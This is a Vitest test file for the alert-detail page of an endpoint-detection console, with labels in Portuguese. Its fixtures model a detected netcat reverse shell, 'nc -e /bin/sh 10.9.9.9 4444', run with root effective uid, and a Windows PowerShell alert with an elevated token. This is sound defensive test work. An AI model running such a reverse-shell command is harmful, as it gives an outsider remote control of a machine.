import { screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { describe, expect, it } from 'vitest';
import type { AlertContext } from '../../api/types';
import { alertFixture } from '../../test/fixtures';
import { installFetch, json, sessionRoutes } from '../../test/mockFetch';
import { renderApp } from '../../test/render';

const G_NC = '1a2b3c4d:300:950';

function fullContext(): AlertContext {
  return {
    source: 'engine',
    process: {
      guid: G_NC,
      pid: 300,
      ppid: 200,
      exe: '/usr/bin/nc',
      cmdline: 'nc -e /bin/sh 10.9.9.9 4444',
      start: 1793561700,
      sha256: '',
    },
    parent: { guid: '1a2b3c4d:200:900', pid: 200, exe: '/usr/bin/bash', cmdline: 'bash -i', user: 'ana' },
    lineage: [
      { guid: G_NC, pid: 300, ppid: 200, exe: '/usr/bin/nc', cmdline: 'nc -e /bin/sh 10.9.9.9 4444', uid: 1000, user: 'ana', euid: 0 },
      { guid: '1a2b3c4d:200:900', pid: 200, ppid: 100, exe: '/usr/bin/bash', cmdline: 'bash -i', uid: 1000, user: 'ana' },
      { pid: 100, ppid: 1, exe: '/usr/sbin/sshd', cmdline: 'sshd: ana [priv]', uid: 0, user: 'root' },
    ],
    user: {
      uid: '1000',
      user: 'ana',
      euid: '0',
      euser: 'root',
      gid: '1000',
      loginuid: '1000',
      login_user: 'ana',
      session_id: '7',
      tty: 'pts/3',
    },
    target: { kind: 'network', path: '', address: '10.9.9.9', port: '4444' },
    container: null,
  };
}

function detail(context: AlertContext | null | undefined, n = 20) {
  return {
    ...alertFixture(n, {
      summary: { pid: 300, ppid: 200, exe: '/usr/bin/nc', parent_exe: '/usr/bin/bash', cmdline: 'nc -e /bin/sh 10.9.9.9 4444', user: 'ana' },
    }),
    notes: [],
    history: [],
    raw: { alert_id: `ext-${n}` },
    context,
  };
}

describe('Detecção com contexto', () => {
  it('shows the affected user, the alert story with the trigger highlighted, the target, and loads the children', async () => {
    const user = userEvent.setup();
    const mock = installFetch([
      ...sessionRoutes('analyst'),
      ['GET', '/api/alerts/a20', () => json(200, detail(fullContext()))],
      [
        'GET',
        '/api/devices/d1/process-tree',
        () =>
          json(200, {
            key: 'guid',
            process: null,
            ancestors: [],
            children: [{ event_id: 'e9', observed_at: '2026-10-21T19:01:00Z', columns: { pid: '400', path: '/bin/sh', cmdline: 'sh' } }],
            lineage: [],
          }),
      ],
    ]);
    renderApp('/alerts/a20');
    expect(await screen.findByRole('heading', { name: 'Alerta 20' })).toBeInTheDocument();

    const assets = screen.getByRole('region', { name: 'Ativos afetados' });
    // the user and who logged in (same here: ana su'd nothing, the effective uid comes from a setuid binary)
    expect(within(assets).getAllByText('ana (1000)', { selector: 'dd' })).toHaveLength(2);
    expect(within(assets).getByText('root (0)')).toBeInTheDocument();
    expect(within(assets).getByText('diferente do real')).toBeInTheDocument();
    expect(within(assets).getByText('pts/3')).toBeInTheDocument();
    expect(within(assets).getByRole('link', { name: 'web-01' })).toHaveAttribute('href', '/devices/d1');

    const story = screen.getByRole('list', { name: 'Cadeia de processos até a detecção' });
    const items = within(story).getAllByRole('listitem');
    // from the root down: sshd → bash → nc (the one that fired)
    expect(items.map((li) => within(li).getByText(/^\/usr\//, { selector: 'strong' }).textContent)).toEqual([
      '/usr/sbin/sshd',
      '/usr/bin/bash',
      '/usr/bin/nc',
    ]);
    const trigger = within(story).getByLabelText('Processo que disparou a detecção');
    expect(trigger).toHaveAttribute('aria-current', 'true');
    expect(within(trigger).getByText(`guid ${G_NC}`)).toBeInTheDocument();
    // never twice: the process and the parent left "O que aconteceu" for the story
    expect(screen.getAllByText('/usr/bin/nc', { selector: 'strong' })).toHaveLength(1);
    expect(screen.queryByText('nc -e /bin/sh 10.9.9.9 4444', { selector: 'dd span' })).not.toBeInTheDocument();

    const target = screen.getByRole('region', { name: 'Alvo' });
    expect(within(target).getByText('Conexão de rede')).toBeInTheDocument();
    expect(within(target).getByText('10.9.9.9:4444')).toBeInTheDocument();

    expect(screen.getByRole('link', { name: 'Árvore de processos' }).getAttribute('href')).toContain(
      `guid=${encodeURIComponent(G_NC)}`,
    );

    await user.click(within(screen.getByRole('region', { name: 'História da detecção' })).getByRole('button', { name: 'Carregar processos filhos' }));
    expect(await within(story).findByText('/bin/sh')).toBeInTheDocument();
    const call = mock.to('GET', '/api/devices/d1/process-tree')[0];
    expect(call.query.get('guid')).toBe(G_NC);
    expect(call.query.get('alert_id')).toBe('a20');
  });

  it('an agent without the context still gets parent → process from the legacy columns', async () => {
    const legacy: AlertContext = {
      ...fullContext(),
      source: 'legacy',
      process: { guid: '', pid: 300, ppid: 200, exe: '/usr/bin/nc', cmdline: 'nc', start: null, sha256: '' },
      parent: { guid: '', pid: 200, exe: 'bash', cmdline: '', user: '' },
      lineage: [],
      user: { uid: '0', user: 'root', euid: '', euser: '', gid: '', loginuid: '', login_user: '', session_id: '', tty: '' },
      target: null,
    };
    installFetch([...sessionRoutes('analyst'), ['GET', '/api/alerts/a21', () => json(200, detail(legacy, 21))]]);
    renderApp('/alerts/a21');
    const story = await screen.findByRole('list', { name: 'Cadeia de processos até a detecção' });
    expect(within(story).getAllByRole('listitem')).toHaveLength(2);
    expect(within(story).getByText('bash')).toBeInTheDocument();
    expect(screen.getByText(/Agente sem o contexto completo/)).toBeInTheDocument();
    expect(screen.queryByRole('region', { name: 'Alvo' })).not.toBeInTheDocument();
  });

  it('a Windows detection shows the SID, the integrity level and the elevated token', async () => {
    const ps = String.raw`C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`;
    const win: AlertContext = {
      ...fullContext(),
      source: 'proc',
      process: { guid: 'win:4242:133000000000000000', pid: 4242, ppid: 900, exe: ps, cmdline: '', start: null, sha256: '' },
      parent: { guid: 'win:900:132999999999999999', pid: 900, exe: String.raw`C:\Windows\explorer.exe`, cmdline: '', user: '' },
      lineage: [
        { guid: 'win:4242:133000000000000000', pid: 4242, ppid: 900, exe: ps, user: String.raw`CORP\ana`, user_sid: 'S-1-5-21-1-2-3-1001', integrity: 'high' },
        { guid: 'win:900:132999999999999999', pid: 900, exe: String.raw`C:\Windows\explorer.exe` },
      ],
      user: {
        uid: '',
        user: String.raw`CORP\ana`,
        euid: '',
        euser: '',
        gid: '',
        loginuid: '',
        login_user: '',
        session_id: '2',
        tty: '',
        user_sid: 'S-1-5-21-1-2-3-1001',
        integrity: 'high',
        elevated: 'true',
        elevation_type: 'full',
      },
      target: { kind: 'file', path: String.raw`C:\Users\ana\x.ps1`, address: '', port: '' },
    };
    installFetch([...sessionRoutes('analyst'), ['GET', '/api/alerts/a23', () => json(200, detail(win, 23))]]);
    renderApp('/alerts/a23');
    const assets = await screen.findByRole('region', { name: 'Ativos afetados' });
    expect(within(assets).getByText('S-1-5-21-1-2-3-1001')).toBeInTheDocument();
    expect(within(assets).getByText('Alta')).toBeInTheDocument();
    expect(within(assets).getByText(/Sim \(completo\)/)).toBeInTheDocument();
    expect(within(assets).getByText('administrador')).toBeInTheDocument();
    const story = screen.getByRole('list', { name: 'Cadeia de processos até a detecção' });
    expect(within(story).getAllByRole('listitem')).toHaveLength(2);
  });

  it('an older API (no context) keeps the original page', async () => {
    installFetch([...sessionRoutes('analyst'), ['GET', '/api/alerts/a22', () => json(200, detail(undefined, 22))]]);
    renderApp('/alerts/a22');
    expect(await screen.findByRole('heading', { name: 'Alerta 22' })).toBeInTheDocument();
    expect(screen.queryByRole('region', { name: 'Ativos afetados' })).not.toBeInTheDocument();
    expect(screen.queryByRole('region', { name: 'História da detecção' })).not.toBeInTheDocument();
    expect(screen.getByText('/usr/bin/nc')).toBeInTheDocument();
    expect(screen.getByRole('link', { name: 'Árvore de processos' })).toHaveAttribute(
      'href',
      `/devices/d1?tab=processes&pid=300&at=${encodeURIComponent('2026-10-21T19:00:00Z')}`,
    );
  });
});
